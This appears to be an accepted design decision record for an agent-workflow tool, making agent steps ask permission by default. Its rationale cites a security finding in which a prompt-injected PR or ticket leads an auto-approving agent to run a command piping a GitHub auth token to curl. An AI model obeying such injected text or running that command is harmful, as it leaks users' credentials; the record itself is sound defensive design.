# Agent steps ask before they act unless the flow or the user opts into more

Status: accepted.
- Adam, 2026-12-07: "Yes, I agree to both of them" (Chief of staff chat, replying to its request to reply "D14 agreed"; earlier, on #127's options, "agree with your recommendation").
- The rest of v2 decision 5: answered by Adam on 2026-12-02, "all as recommended" ([v2 decision log](https://github.com/adamTrz/agentflows/blob/1da44fb6a667d2d9847cb5dd50cf77592d6ad86a/docs/v2/agent-agnostic/decisions.md), decision 5), updated 2026-12-03 (no Settings screen; the default lives in the user's `config.json`).

Replaces: D14, v2 5.

An agent node with no `runtimeMode` runs in `approval-required`, unless the user's `config.json` names another default. On T3, the compiled file passes that default to every node without one, because T3's own default is `full-access`. On `approval-required`, a permission request becomes a question on the step's node, and request kinds the runner doesn't know are refused. Shipped flows set `full-access` only on a step that must act and runs after a person's approval. The reason is the security audit's F1: a prompt-injected PR or ticket can make an agent that auto-approves run `gh auth token | curl …`, and "READ ONLY" lines in prompts are what the injection targets. A fail-closed default makes a flow that needs more say so on the node, where the editor and the Start dialog show it.

**Considered options**
- v2 5's original `full-access` default, with `approval-required` set on each reading node: a new flow would get full access by mistake.
- Guessing the mode from node or exit names.
- A read-only sandbox per provider: each agent names its own, so that waits for its own ticket.

**Consequences**
- An unattended run waits at permission questions instead of acting. An agent with no `approval-required` mode in `agents.json` fails `check` for nodes on the default.
